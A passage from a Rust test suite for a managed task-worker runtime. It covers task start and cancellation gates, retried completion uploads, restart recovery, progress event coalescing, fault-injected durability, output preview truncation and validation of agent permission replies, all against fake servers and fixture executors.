    let stop = runtime.stop_handle();
    let completed = server.requests.clone();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..400 {
                if completed
                    .lock()
                    .unwrap()
                    .iter()
                    .any(|(p, _)| p == "/api/endpoints/worker/complete")
                {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            let _ = handle.await;
        })
        .await;
    // Polling and heartbeats stayed live while the child ran.
    let heartbeats = progress.lock().unwrap().len();
    assert!(
        heartbeats >= 2,
        "expected heartbeats during work, got {heartbeats}"
    );
    assert!(*polls.lock().unwrap() >= 2);
    let outcomes = server.hits("/api/endpoints/worker/complete");
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
}

#[tokio::test]
async fn managed_start_cancel_prevents_spawn() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let mut cancelled = start_ok("task_00000000000000000001");
    cancelled["cancelRequested"] = json!(true);
    cancelled["authorized"] = json!(true);
    let server = FakeServer::start(Arc::new(move |path: &str, _body: &Value| match path {
        "/api/endpoints/worker/start" => (200, cancelled.clone()),
        "/api/endpoints/worker/complete" => (200, ack_view(_body, "cap.child")),
        _ => (200, json!({"ok": true})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    runtime
        .execute_assignment(&assignment(json!({})))
        .await
        .unwrap();
    let outcomes = server.hits("/api/endpoints/worker/complete");
    assert_eq!(outcomes[0]["state"], json!("cancelled"));
    assert_eq!(outcomes[0]["errorCode"], json!("managed_task_cancelled"));
    assert!(managed_dir(dir.path())
        .join("spool")
        .read_dir()
        .map(|mut d| d.next().is_none())
        .unwrap_or(true));
}

#[tokio::test]
async fn managed_lost_completion_ack_retries_same_outcome() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let attempts = Arc::new(Mutex::new(0usize));
    let attempts_h = attempts.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/complete" => {
                *attempts_h.lock().unwrap() += 1;
                completed_h.lock().unwrap().push(body.clone());
                let attempt = *attempts_h.lock().unwrap();
                if attempt < 2 {
                    // A malformed success body is never an ACK — the outcome
                    // stays pending.
                    (200, json!({"ok": true}))
                } else if attempt < 3 {
                    // Lost ACK — the upload retries the same outcome.
                    (
                        503,
                        json!({"ok": false, "code": "unavailable", "error": "try later"}),
                    )
                } else {
                    (200, ack_view(body, "cap.child"))
                }
            }
            _ => (200, json!({"ok": true})),
        }
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    runtime
        .execute_assignment(&assignment(json!({})))
        .await
        .unwrap();
    assert!(*attempts.lock().unwrap() >= 3);
    let outcomes = completed.lock().unwrap();
    // Every retry carries the identical durable outcome — no re-execution.
    assert!(outcomes.windows(2).all(|w| w[0] == w[1]));
    assert!(pending_uploads(dir.path()).unwrap().is_empty());
}

#[test]
fn managed_restart_launched_settles_unknown_without_replay() {
    let dir = tempfile::tempdir().unwrap();
    let record = accept(dir.path(), &assignment(json!({}))).unwrap();
    assert_eq!(record.state, "accepted");
    let launched = mark_launched(dir.path(), "task_00000000000000000001").unwrap();
    assert_eq!(restart_state(&launched), ManagedTaskOutcomeState::Unknown);
    let unknowns = launched_unknowns(dir.path()).unwrap();
    assert_eq!(unknowns.len(), 1);
    // Re-accept of the same assignment returns the launched record — the
    // runtime settles it unknown rather than re-executing.
    let dup = accept(dir.path(), &assignment(json!({}))).unwrap();
    assert_eq!(dup.state, "launched");
}

#[tokio::test]
async fn managed_restart_unknown_uploaded_on_recovery() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    accept(dir.path(), &assignment(json!({}))).unwrap();
    mark_launched(dir.path(), "task_00000000000000000001").unwrap();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        "/api/endpoints/worker/poll" => (200, poll_body(json!([]), json!([]), json!([]))),
        _ => (200, json!({"ok": true})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..400 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            let _ = handle.await;
        })
        .await;
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes[0]["state"], json!("unknown"));
    assert_eq!(outcomes[0]["errorCode"], json!("managed_execution_unknown"));
}

/* ---------------------------- fake agent path ---------------------------- */

struct FakeAgentExecutor {
    permission_reply: Arc<Mutex<Option<oneshot::Sender<ExecutionPermissionResolution>>>>,
    prompt_seen: Arc<Mutex<Option<String>>>,
    cwd_seen: Arc<Mutex<Option<PathBuf>>>,
    progress_seen: Arc<Mutex<Vec<String>>>,
    stop_reason: &'static str,
    cleanup_complete: bool,
}

impl AgentExecutor for FakeAgentExecutor {
    fn summary(&self) -> crate::agent::execution::AgentExecutionSummary {
        crate::agent::execution::AgentExecutionSummary {
            id: "profile.fake".to_string(),
            display_name: "Fake".to_string(),
            description: None,
            enabled: true,
            detected: None,
            transport: None,
        }
    }

    fn start(
        &self,
        _operation_id: &str,
        prompt: &str,
        _model: Option<String>,
        _effort: Option<String>,
        cwd: Option<PathBuf>,
        _resume: Option<String>,
        handlers: ExecutionHandlers,
    ) -> Execution {
        *self.cwd_seen.lock().unwrap() = cwd;
        let permission_reply = self.permission_reply.clone();
        let progress_seen = self.progress_seen.clone();
        let prompt_seen = self.prompt_seen.clone();
        let stop_reason = self.stop_reason;
        let cleanup_complete = self.cleanup_complete;
        let prompt = prompt.to_string();
        let (tx, rx) = oneshot::channel();
        tokio::task::spawn_local(async move {
            if (handlers.before_prompt)().await.is_err() {
                let _ = tx.send(Err(crate::error::entry_error(
                    "agent_prompt_denied",
                    "The prompt was not authorized.",
                )));
                return;
            }
            // The prompt marker lands only after authorization — a denied
            // prompt is never observed as delivered.
            *prompt_seen.lock().unwrap() = Some(prompt.to_string());
            let _ =
                (handlers.on_progress)(ExecutionProgressKind::Message, "working".to_string()).await;
            let resolution = (handlers.request_permission)(ExecutionPermissionPrompt {
                session_id: "s1".to_string(),
                tool_call: crate::agent::execution::ExecutionPermissionToolCall {
                    tool_call_id: "t1".to_string(),
                    title: "Write".to_string(),
                    name: None,
                    kind: None,
                    status: None,
                    content: vec![],
                    raw_input: None,
                    locations: vec![],
                },
                options: vec![ExecutionPermissionOption {
                    option_id: "allow".to_string(),
                    name: "Allow".to_string(),
                    kind: "allow_once".to_string(),
                }],
            })
            .await;
            let text = match resolution {
                Ok(ExecutionPermissionResolution::Selected { option_id }) => {
                    format!("agent-finished:{option_id}")
                }
                Ok(ExecutionPermissionResolution::Cancelled) => "agent-cancelled".to_string(),
                Err(error) => {
                    let _ = tx.send(Err(error));
                    return;
                }
            };
            let _ = tx.send(Ok(ExecutionResult {
                stop_reason: stop_reason.to_string(),
                text,
                cleanup_complete,
                session_id: None,
            }));
            drop(progress_seen);
            drop(permission_reply);
        });
        Execution {
            cancel: Rc::new(|| Box::pin(async {})),
            result: rx,
        }
    }
}

struct FakeDirectory {
    executor: Rc<dyn AgentExecutor>,
}

impl AgentDirectory for FakeDirectory {
    fn list(
        &self,
    ) -> futures_util::future::LocalBoxFuture<
        '_,
        crate::error::Result<Vec<crate::agent::execution::AgentExecutionSummary>>,
    > {
        Box::pin(async move { Ok(vec![]) })
    }

    fn get(&self, profile_id: &str) -> Option<Rc<dyn AgentExecutor>> {
        if profile_id == "profile.fake" {
            Some(self.executor.clone())
        } else {
            None
        }
    }
}

type ProgressProgram = Box<
    dyn Fn(
        ExecutionHandlers,
    ) -> futures_util::future::LocalBoxFuture<'static, crate::error::Result<()>>,
>;

struct ProgressAgent(ProgressProgram);

impl AgentExecutor for ProgressAgent {
    fn summary(&self) -> crate::agent::execution::AgentExecutionSummary {
        crate::agent::execution::AgentExecutionSummary {
            id: "profile.fake".to_string(),
            display_name: "Progress fixture".to_string(),
            description: None,
            enabled: true,
            detected: None,
            transport: None,
        }
    }

    fn start(
        &self,
        _operation_id: &str,
        _prompt: &str,
        _model: Option<String>,
        _effort: Option<String>,
        _cwd: Option<PathBuf>,
        _resume: Option<String>,
        handlers: ExecutionHandlers,
    ) -> Execution {
        let program = (self.0)(handlers);
        let (tx, rx) = oneshot::channel();
        tokio::task::spawn_local(async move {
            let result = program.await.map(|()| ExecutionResult {
                text: "finished".to_string(),
                stop_reason: "end_turn".to_string(),
                cleanup_complete: true,
                session_id: None,
            });
            let _ = tx.send(result);
        });
        Execution {
            cancel: Rc::new(|| Box::pin(async {})),
            result: rx,
        }
    }
}

fn progress_agent_runtime(
    dir: &std::path::Path,
    config: &mut ManagedConfig,
    program: ProgressProgram,
) -> (ManagedRuntime, ManagedTaskAssignment) {
    let mut task = assignment(json!({"prompt": "fixture"}));
    task.capability_id = "cap.agent".to_string();
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: task.capability_id.clone(),
        profile_id: "profile.fake".to_string(),
        label: "Progress fixture".to_string(),
        revision: 1,
        enabled: true,
    }];
    let runtime = runtime(dir, config).with_agent_directory(Rc::new(FakeDirectory {
        executor: Rc::new(ProgressAgent(program)),
    }));
    (runtime, task)
}

fn event_ok(body: &Value) -> (u16, Value) {
    let events = body["events"].as_array().unwrap();
    (
        200,
        json!({
            "taskId": body["taskId"],
            "accepted": events.len(),
            "lastSeq": events.last().map(|event| &event["seq"]).cloned().unwrap_or(json!(0)),
        }),
    )
}

#[tokio::test]
async fn managed_progress_coalesces_and_flushes_final_projection_without_pacing_delay() {
    let dir = tempfile::tempdir().unwrap();
    let initial = Arc::new(tokio::sync::Notify::new());
    let initial_h = initial.clone();
    let (final_seen, final_event) = oneshot::channel();
    let final_seen = Mutex::new(Some(final_seen));
    let release = Arc::new((Mutex::new(false), std::sync::Condvar::new()));
    let release_h = release.clone();
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/start" => (200, start_ok(body["taskId"].as_str().unwrap())),
        "/api/endpoints/worker/event" => {
            match body["events"][0]["payload"]["text"].as_str() {
                Some("chunk 0") => initial_h.notify_one(),
                Some("chunk 19") => {
                    final_seen.lock().unwrap().take().unwrap().send(()).unwrap();
                    let _reply = release_h
                        .1
                        .wait_while(release_h.0.lock().unwrap(), |ready| !*ready)
                        .unwrap();
                }
                _ => {}
            }
            event_ok(body)
        }
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.agent")),
        _ => (404, json!({})),
    }));
    let release = ReleaseFixtureReply(release);
    let mut config = config_at(dir.path(), &server.origin);
    config.heartbeat_ms = None;
    let (runtime, task) = progress_agent_runtime(
        dir.path(),
        &mut config,
        Box::new(move |handlers| {
            let initial = initial.clone();
            Box::pin(async move {
                (handlers.before_prompt)().await?;
                for index in 0..20 {
                    (handlers.on_progress)(
                        ExecutionProgressKind::Message,
                        format!("chunk {index}"),
                    )
                    .await?;
                    if index == 0 {
                        // Observe the leading request before producing the rest.
                        initial.notified().await;
                    } else if index < 19 {
                        tokio::time::sleep(Duration::from_millis(2)).await;
                    }
                }
                Ok(())
            })
        }),
    );

    tokio::time::timeout(Duration::from_millis(1_750), async {
        let (result, ()) = tokio::join!(runtime.execute_assignment(&task), async {
            final_event.await.unwrap();
            // A withheld progress reply must not put the known result
            // at risk, nor let its completion overtake the last event.
            loop {
                if load_record(dir.path(), &task.task_id)
                    .unwrap()
                    .is_some_and(|record| record.outcome.is_some())
                {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(5)).await;
            }
            assert!(server.hits("/api/endpoints/worker/complete").is_empty());
            drop(release);
        });
        result.unwrap();
    })
    .await
    .expect("progress pacing must not delay task completion");
    let events = server.hits("/api/endpoints/worker/event");
    assert_eq!(events.len(), 2);
    assert_eq!(events[0]["events"][0]["payload"]["text"], "chunk 0");
    assert_eq!(events[1]["events"][0]["payload"]["text"], "chunk 19");
    assert_eq!(server.hits("/api/endpoints/worker/complete").len(), 1);
}

#[tokio::test]
async fn managed_active_events_replace_heartbeats_and_deduplicate_identical_progress() {
    let dir = tempfile::tempdir().unwrap();
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/start" => (200, start_ok(body["taskId"].as_str().unwrap())),
        "/api/endpoints/worker/event" => event_ok(body),
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.agent")),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.heartbeat_ms = Some(300);
    config.progress_flush_ms = Some(0);
    let (runtime, task) = progress_agent_runtime(
        dir.path(),
        &mut config,
        Box::new(|handlers| {
            Box::pin(async move {
                (handlers.on_progress)(
                    ExecutionProgressKind::Session,
                    "fixture-session".to_string(),
                )
                .await?;
                (handlers.before_prompt)().await?;
                for index in 0..7 {
                    let text = format!("chunk {index}");
                    (handlers.on_progress)(ExecutionProgressKind::Message, text.clone()).await?;
                    tokio::time::sleep(Duration::from_millis(65)).await;
                    (handlers.on_progress)(ExecutionProgressKind::Message, text).await?;
                    tokio::time::sleep(Duration::from_millis(65)).await;
                }
                Ok(())
            })
        }),
    );
    tokio::time::timeout(Duration::from_secs(5), runtime.execute_assignment(&task))
        .await
        .unwrap()
        .unwrap();
    let requests = server.requests.lock().unwrap();
    let paths: Vec<_> = requests.iter().map(|(path, _)| path.as_str()).collect();
    assert_eq!(
        &paths[..3],
        [
            "/api/endpoints/worker/start",
            "/api/endpoints/worker/event",
            "/api/endpoints/worker/start",
        ],
        "the session event must precede the before-prompt gate"
    );
    let events: Vec<_> = requests
        .iter()
        .filter(|(path, _)| path == "/api/endpoints/worker/event")
        .map(|(_, body)| body["events"].as_array().unwrap())
        .collect();
    assert!(
        events.iter().all(|batch| batch.len() == 1),
        "unexpected empty heartbeat"
    );
    assert_eq!(events.len(), 8);
    assert_eq!(events[0][0]["kind"], "agent.session");
    assert_eq!(events[0][0]["payload"]["sessionId"], "fixture-session");
    for (index, batch) in events.iter().skip(1).enumerate() {
        assert_eq!(batch[0]["payload"]["text"], format!("chunk {index}"));
    }
}

struct CountingAgentExecutor {
    effects: Arc<std::sync::atomic::AtomicUsize>,
    text: String,
}

impl AgentExecutor for CountingAgentExecutor {
    fn summary(&self) -> crate::agent::execution::AgentExecutionSummary {
        crate::agent::execution::AgentExecutionSummary {
            id: "profile.fake".to_string(),
            display_name: "Counting fixture".to_string(),
            description: None,
            enabled: true,
            detected: None,
            transport: None,
        }
    }

    fn start(
        &self,
        _operation_id: &str,
        _prompt: &str,
        _model: Option<String>,
        _effort: Option<String>,
        _cwd: Option<PathBuf>,
        _resume: Option<String>,
        handlers: ExecutionHandlers,
    ) -> Execution {
        let effects = self.effects.clone();
        let text = self.text.clone();
        let (tx, rx) = oneshot::channel();
        tokio::task::spawn_local(async move {
            let result = (handlers.before_prompt)().await.map(|()| {
                effects.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                ExecutionResult {
                    text,
                    stop_reason: "end_turn".to_string(),
                    cleanup_complete: true,
                    session_id: None,
                }
            });
            let _ = tx.send(result);
        });
        Execution {
            cancel: Rc::new(|| Box::pin(async {})),
            result: rx,
        }
    }
}

#[test]
fn managed_durability_faults_are_isolated() {
    let first = tempfile::tempdir().unwrap();
    let second = tempfile::tempdir().unwrap();
    let task = assignment(json!({}));
    for root in [first.path(), second.path()] {
        accept(root, &task).unwrap();
    }
    let outcome = ManagedTaskOutcome {
        task_id: task.task_id.clone(),
        lease_id: task.lease_id.clone(),
        lease_seq: task.lease_seq,
        state: ManagedTaskOutcomeState::Succeeded,
        result: json!({"completed": true}),
        error_code: None,
    };
    let hooks = super::test_hooks::install(first.path(), &task.task_id);
    hooks.outcome_write.fail_next(1);
    let mut other_task = task.clone();
    other_task.task_id = "task_00000000000000000002".to_string();
    accept(first.path(), &other_task).unwrap();
    let mut other_outcome = outcome.clone();
    other_outcome.task_id = other_task.task_id.clone();
    record_outcome(first.path(), &other_task.task_id, other_outcome).unwrap();
    record_outcome(second.path(), &task.task_id, outcome.clone()).unwrap();
    assert!(record_outcome(first.path(), &task.task_id, outcome.clone()).is_err());
    assert_eq!(
        hooks
            .outcome_write
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        1
    );
    record_outcome(first.path(), &task.task_id, outcome).unwrap();
}

#[tokio::test]
async fn managed_durability_agent_spool_failure_keeps_completed_text() {
    let dir = tempfile::tempdir().unwrap();
    let mut task = assignment(json!({"prompt": "fixture"}));
    task.capability_id = "cap.agent".to_string();
    let hooks = super::test_hooks::install(dir.path(), &task.task_id);
    hooks.agent_spool_write.fail_next(1);
    let server = FakeServer::start(Arc::new(|path, body| match path {
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.agent")),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fixture".to_string(),
        revision: 1,
        enabled: true,
    }];
    let effects = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let text = "retained completed result".to_string();
    let runtime = runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory {
        executor: Rc::new(CountingAgentExecutor {
            effects: effects.clone(),
            text: text.clone(),
        }),
    }));
    runtime.execute_assignment(&task).await.unwrap();
    runtime.execute_assignment(&task).await.unwrap();
    assert_eq!(
        hooks
            .agent_spool_write
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        1
    );
    assert_eq!(effects.load(std::sync::atomic::Ordering::SeqCst), 1);
    assert_eq!(server.hits("/api/endpoints/worker/complete").len(), 1);
    let record = load_record(dir.path(), &task.task_id).unwrap().unwrap();
    assert_eq!(record.state, "uploaded");
    let outcome = record.outcome.unwrap();
    assert_eq!(outcome.state, ManagedTaskOutcomeState::Succeeded);
    assert_eq!(outcome.result["stdout"]["preview"], json!(text));
    assert_eq!(
        read_task_output(
            dir.path(),
            &task.task_id,
            ManagedOutputStream::Stdout,
            0,
            65_536
        )
        .unwrap()
        .bytes,
        text.as_bytes()
    );
}

#[tokio::test]
async fn managed_durability_command_preview_failure_keeps_completed_outcome() {
    let dir = tempfile::tempdir().unwrap();
    let marker = dir.path().join("effect.marker");
    let task = assignment(json!({}));
    let hooks = super::test_hooks::install(dir.path(), &task.task_id);
    hooks.command_preview.fail_next(1);
    let server = FakeServer::start(Arc::new(|path, body| match path {
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.child")),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    let mut spec = command_spec("marker");
    spec.working_dir = Some(dir.path().to_string_lossy().into_owned());
    spec.env.insert(
        "MANAGED_MARKER_PATH".to_string(),
        marker.display().to_string(),
    );
    config.commands = vec![spec];
    let runtime = runtime(dir.path(), &config);
    runtime.execute_assignment(&task).await.unwrap();
    runtime.execute_assignment(&task).await.unwrap();
    assert_eq!(
        hooks
            .command_preview
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        1
    );
    assert_eq!(std::fs::read_to_string(&marker).unwrap(), "ran\n");
    assert_eq!(server.hits("/api/endpoints/worker/complete").len(), 1);
    let outcome = load_record(dir.path(), &task.task_id)
        .unwrap()
        .unwrap()
        .outcome
        .unwrap();
    assert_eq!(outcome.state, ManagedTaskOutcomeState::Succeeded);
    assert_eq!(outcome.result["exitCode"], json!(0));
    assert!(outcome.result["stdout"]["preview"]
        .as_str()
        .unwrap()
        .contains("completed fixture"));
}

#[tokio::test]
async fn managed_start_gate_rejects_foreign_cancellation() {
    let dir = tempfile::tempdir().unwrap();
    let task = assignment(json!({}));
    let server = FakeServer::start(Arc::new(|path, body| match path {
        "/api/endpoints/worker/start" => (
            200,
            json!({
                "taskId": "task_00000000000000000002",
                "leaseId": "lease_00000000000000000001",
                "leaseSeq": 1,
                "authorized": true,
                "cancelRequested": true,
            }),
        ),
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.child")),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.commands = vec![command_spec("marker")];
    let runtime = runtime(dir.path(), &config);
    let error = runtime.execute_assignment(&task).await.unwrap_err();
    assert_eq!(error.code, "managed_start_denied");
    let record = load_record(dir.path(), &task.task_id).unwrap().unwrap();
    assert_eq!(record.state, "accepted");
    assert!(record.outcome.is_none());
    assert!(server.hits("/api/endpoints/worker/complete").is_empty());
}

#[tokio::test]
async fn managed_start_gate_observes_cancel_during_before_prompt_reply() {
    struct Release(Arc<(Mutex<bool>, std::sync::Condvar)>);
    impl Drop for Release {
        fn drop(&mut self) {
            *self.0 .0.lock().unwrap() = true;
            self.0 .1.notify_all();
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let mut task = assignment(json!({"prompt": "fixture"}));
    task.capability_id = "cap.agent".to_string();
    let starts = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let starts_h = starts.clone();
    let (hit, reached) = oneshot::channel();
    let hit = Arc::new(Mutex::new(Some(hit)));
    let release = Arc::new((Mutex::new(false), std::sync::Condvar::new()));
    let guard = Release(release.clone());
    let server = FakeServer::start(Arc::new(move |path, body| match path {
        "/api/endpoints/worker/start" => {
            let count = starts_h.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            if count == 1 {
                let _ = hit.lock().unwrap().take().unwrap().send(());
                let mut ready = release.0.lock().unwrap();
                while !*ready {
                    ready = release.1.wait(ready).unwrap();
                }
            }
            (200, start_ok("task_00000000000000000001"))
        }
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => (200, ack_view(body, "cap.agent")),
        _ => (404, json!({})),
    }));
    let mut config = config_at(dir.path(), &server.origin);
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fixture".to_string(),
        revision: 1,
        enabled: true,
    }];
    let effects = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let runtime = runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory {
        executor: Rc::new(CountingAgentExecutor {
            effects: effects.clone(),
            text: "must not execute".to_string(),
        }),
    }));
    let (cancel, _receiver) = tokio::sync::watch::channel(false);
    let controller_cancel = cancel.clone();
    let execution = runtime.execute_assignment_with_cancel(&task, &cancel);
    let cancellation = async move {
        tokio::time::timeout(std::time::Duration::from_secs(8), reached)
            .await
            .unwrap()
            .unwrap();
        controller_cancel.send_replace(true);
        drop(guard);
    };
    let (result, ()) = tokio::join!(execution, cancellation);
    result.unwrap();
    assert_eq!(starts.load(std::sync::atomic::Ordering::SeqCst), 2);
    assert_eq!(effects.load(std::sync::atomic::Ordering::SeqCst), 0);
    let record = load_record(dir.path(), &task.task_id).unwrap().unwrap();
    assert_ne!(
        record.outcome.unwrap().state,
        ManagedTaskOutcomeState::Succeeded
    );
}

fn preview_result(bytes: &[u8]) -> Value {
    let dir = tempfile::tempdir().unwrap();
    let stdout = dir.path().join("stdout");
    let stderr = dir.path().join("stderr");
    crate::private_fs::private_write_atomic(&stdout, bytes).unwrap();
    crate::private_fs::private_write_atomic(&stderr, b"").unwrap();
    super::runtime::task_result(
        "task_preview",
        &stdout,
        &stderr,
        bytes.len() as u64,
        0,
        Some(0),
    )
    .unwrap()
}

#[test]
fn managed_output_preview_lossy_expansion_is_truncated() {
    let result = preview_result(&vec![0xff; 10_000]);
    assert_eq!(result["stdout"]["bytes"], json!(10_000));
    assert_eq!(result["stdout"]["lossy"], json!(true));
    assert_eq!(result["stdout"]["truncated"], json!(true));
    assert!(result["stdout"]["preview"].as_str().unwrap().len() <= 16_384);
}

#[test]
fn managed_output_preview_valid_split_is_not_lossy() {
    let text = format!("{}界", "a".repeat(16_383));
    let result = preview_result(text.as_bytes());
    assert_eq!(result["stdout"]["preview"], json!("a".repeat(16_383)));
    assert_eq!(result["stdout"]["lossy"], json!(false));
    assert_eq!(result["stdout"]["truncated"], json!(true));
}

#[test]
fn managed_output_preview_exact_boundary_and_incomplete_eof_are_distinct() {
    let text = format!("{}界", "a".repeat(16_381));
    let result = preview_result(text.as_bytes());
    assert_eq!(result["stdout"]["preview"], json!(text));
    assert_eq!(result["stdout"]["lossy"], json!(false));
    assert_eq!(result["stdout"]["truncated"], json!(false));

    let result = preview_result(&[b'a', 0xe7, 0x95]);
    assert_eq!(result["stdout"]["preview"], json!("a\u{fffd}"));
    assert_eq!(result["stdout"]["lossy"], json!(true));
    assert_eq!(result["stdout"]["truncated"], json!(false));
}

#[test]
fn managed_output_preview_missing_nonempty_spool_is_not_empty_success() {
    let dir = tempfile::tempdir().unwrap();
    let stdout = dir.path().join("stdout");
    let stderr = dir.path().join("stderr");
    crate::private_fs::private_write_atomic(&stderr, b"").unwrap();
    assert!(super::runtime::task_result("task_preview", &stdout, &stderr, 1, 0, Some(0)).is_err());
}

#[test]
fn managed_output_preview_short_tail_is_rejected() {
    let dir = tempfile::tempdir().unwrap();
    let stdout = dir.path().join("stdout");
    let stderr = dir.path().join("stderr");
    crate::private_fs::private_write_atomic(&stdout, &vec![b'a'; 20_000]).unwrap();
    crate::private_fs::private_write_atomic(&stderr, b"").unwrap();
    assert!(
        super::runtime::task_result("task_preview", &stdout, &stderr, 32_768, 0, Some(0)).is_err()
    );
}

fn pending_permission_reply(body: &Value) -> Value {
    json!({
        "permission": {
            "permissionId": body["permissionId"],
            "taskId": body["taskId"],
            "state": "pending",
            "prompt": body["prompt"],
            "selectedOptionId": null,
        },
        "idempotent": false,
    })
}

fn permission_reply_fixture() -> Value {
    pending_permission_reply(&json!({
        "permissionId": "mperm_00000000000000000000000000000001",
        "taskId": "task_00000000000000000001",
        "prompt": {
            "sessionId": "fixture-session",
            "toolCall": {
                "toolCallId": "fixture-tool",
                "title": "Fixture operation",
                "name": null,
                "kind": null,
                "status": null,
                "content": [],
                "rawInput": null,
                "locations": [],
            },
            "options": [{"optionId": " allow/once ", "name": "Allow once", "kind": "allow_once"}],
        },
    }))
}

#[test]
fn managed_permission_wire_requires_idempotent() {
    let mut value = permission_reply_fixture();
    value.as_object_mut().unwrap().remove("idempotent");
    assert!(serde_json::from_value::<super::wire::ManagedPermissionCreated>(value).is_err());
}

#[test]
fn managed_permission_wire_requires_nullable_selection_key() {
    let mut value = permission_reply_fixture();
    value["permission"]
        .as_object_mut()
        .unwrap()
        .remove("selectedOptionId");
    assert!(serde_json::from_value::<super::wire::ManagedPermissionCreated>(value).is_err());
}

#[test]
fn managed_permission_wire_keeps_null_and_exact_opaque_selection() {
    let mut value = permission_reply_fixture();
    let pending =
        serde_json::from_value::<super::wire::ManagedPermissionCreated>(value.clone()).unwrap();
    assert!(pending.permission.selected_option_id.is_none());
    assert!(!pending.idempotent);
    value["permission"]["state"] = json!("resolved");
    value["permission"]["selectedOptionId"] = json!(" allow/once ");
    let resolved = serde_json::from_value::<super::wire::ManagedPermissionCreated>(value).unwrap();
    assert_eq!(
        resolved.permission.selected_option_id.as_deref(),
        Some(" allow/once ")
    );
}

fn validate_permission_fixture(
    patch: impl FnOnce(&mut ManagedPermissionRecord),
) -> crate::Result<()> {
    let mut created: ManagedPermissionCreated =
        serde_json::from_value(permission_reply_fixture()).unwrap();
    let permission_id = created.permission.permission_id.clone();
    let prompt = created.permission.prompt.clone();
    patch(&mut created.permission);
    super::runtime::validate_permission_reply(
        &created.permission,
        &assignment(json!({})),
        &permission_id,
        &prompt,
    )
}

#[test]
fn managed_permission_reply_accepts_pending_and_exact_resolved_option() {
    assert!(validate_permission_fixture(|_| {}).is_ok());
    assert!(validate_permission_fixture(|permission| {
        permission.state = "resolved".to_string();
        permission.selected_option_id = Some(" allow/once ".to_string());
    })
    .is_ok());
}

#[test]
fn managed_permission_reply_rejects_foreign_identity() {
    assert!(validate_permission_fixture(|permission| {
        permission.permission_id.push_str("_foreign");
    })
    .is_err());
    assert!(validate_permission_fixture(|permission| {
        permission.task_id.push_str("_foreign");
    })
    .is_err());
}

#[test]
fn managed_permission_reply_rejects_changed_prompt() {
    assert!(validate_permission_fixture(|permission| {
        permission.prompt["sessionId"] = json!("another-session");
    })
    .is_err());
    assert!(validate_permission_fixture(|permission| {
        permission.prompt["toolCall"]["title"] = json!("another-operation");
    })
    .is_err());
}

#[test]
fn managed_permission_reply_rejects_unknown_state() {
    assert!(validate_permission_fixture(|permission| {
        permission.state = "unrecognized".to_string();
    })
    .is_err());
}

#[test]
fn managed_permission_reply_rejects_selection_on_pending() {
    assert!(validate_permission_fixture(|permission| {
